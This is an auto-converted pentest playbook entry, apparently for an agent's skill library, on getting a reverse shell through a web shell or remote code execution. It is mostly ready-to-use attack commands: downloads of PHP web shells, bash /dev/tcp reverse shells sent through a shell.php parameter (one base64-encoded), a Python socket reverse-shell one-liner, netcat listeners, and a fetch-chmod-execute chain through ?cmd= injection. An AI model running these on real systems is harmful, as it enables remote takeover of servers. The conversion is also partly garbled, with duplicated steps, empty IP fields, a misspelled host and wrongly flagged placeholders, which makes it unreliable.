---
id: challenge-web-reverse-shell-2900ee
name: web reverse shell
description: Replace the $ip and the $port in the script with your local ip and port.
category: pwn
triggers: [web reverse shell, general, unknown, web, reverse, shell]
tools: [burpsuite, sqlmap, curl, wget, netcat, python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-9ba1b694c70a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# web reverse shell

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-9ba1b694c70a.json` (`TECH-4E0042106F854351`)
**Source validation:** `imported`

## When to use

- web reverse shell
- general
- Unknown

## Steps

### 1. PHP Reverse Shell (Linux)

Replace the $ip and the $port in the script with your local ip and port.

```bash
# From local script (it's stored by default in Kali or Parrot)
cp /usr/share/webshell/php/php-reverse-shell.php ./shell.php

# From repo (https://github.com/pentestmonkey/php-reverse-shell)
wget https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/master/php-reverse-shell.php -O shell.php
# From repo (https://github.com/flozz/p0wny-shell)
wget https://raw.githubusercontent.com/flozz/p0wny-shell/master/shell.php -O shell.php
```

### 2. Using Web Shell

Create a PHP script to allow us to execute arbitrary command. Then upload it to target website. Now we might be able to execute arbitrary command, in short, reverse shell as below.

### 3. Using Web Shell (command 2)

Create a PHP script to allow us to execute arbitrary command. Then upload it to target website. Now we might be able to execute arbitrary command, in short, reverse shell as below.

```bash
curl https://victim.com/uploads/shell.php?test='bash -c "bash -i >& /dev/tcp/{target_ip}/4444 0>&1"'

# Base64 encoded payload
curl https://victim.com/uploads/shell.php?test='echo YmFzaCAtYyAiYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuMS80NDQ0IDA+JjEi | base64 -d | bash'
```

### 4. Python Reverse Shell (Linux)

It's required to upload a payload and command execution in the target website for successful. First, create a Python file e.g. "revshell.py". Replace the ip and the port with your own. Then upload it to the target website. Next start a listener in local machine. Now we need to command execution by somehow in the target website. If success, we should get a shell.

```python
# revshell.py
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])
```

### 5. Python Reverse Shell (Linux) (command 2)

It's required to upload a payload and command execution in the target website for successful. First, create a Python file e.g. "revshell.py". Replace the ip and the port with your own. Then upload it to the target website. Next start a listener in local machine. Now we need to command execution by somehow in the target website. If success, we should get a shell.

```bash
nc -lvnp 4444
```

### 6. Python Reverse Shell (Linux) (command 3)

It's required to upload a payload and command execution in the target website for successful. First, create a Python file e.g. "revshell.py". Replace the ip and the port with your own. Then upload it to the target website. Next start a listener in local machine. Now we need to command execution by somehow in the target website. If success, we should get a shell.

```bash
python3 /path/to/revshell.py
```

### 7. 1. Create a shell script to reverse shell.

This file is named "revshell.sh".

```bash
#!/bin/bash
bash -i >& /dev/tcp// 0>&1
```

### 8. 2. Upload the script to website

Start web server in local machine to upload the script. Then upload it by remote code execution in target website. To confirm the script uploaded, execute the following RCE.

```bash
python3 -m http.server 8000
```

### 9. 2. Upload the script to website (command 2)

Start web server in local machine to upload the script. Then upload it by remote code execution in target website. To confirm the script uploaded, execute the following RCE.

```bash
https://vulnerable.com/?cmd=wget http://:8000/revshell.sh
# or
https://vulnerable.com/?cmd=curl :8000/revshell.sh
```

### 10. 2. Upload the script to website (command 3)

Start web server in local machine to upload the script. Then upload it by remote code execution in target website. To confirm the script uploaded, execute the following RCE.

```bash
https://vulnerable.com/?cmd=ls
```

### 11. 3. Get a shell

Start listener for getting a shell in local machine. Now execute the uploaded script via RCE. We should now get the target shell.

```bash
nc -lvnp 4444
```

### 12. 3. Get a shell (command 2)

Start listener for getting a shell in local machine. Now execute the uploaded script via RCE. We should now get the target shell.

```bash
# 1. Change permission for the script
https://vulenrable.com/?cmd=chmod 777 revshell.sh
# 2. Execute the script
https://vulnerable.com/?cmd=./revshell.sh
```

## Placeholders to review

`AF_INET`, `SOCK_STREAM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
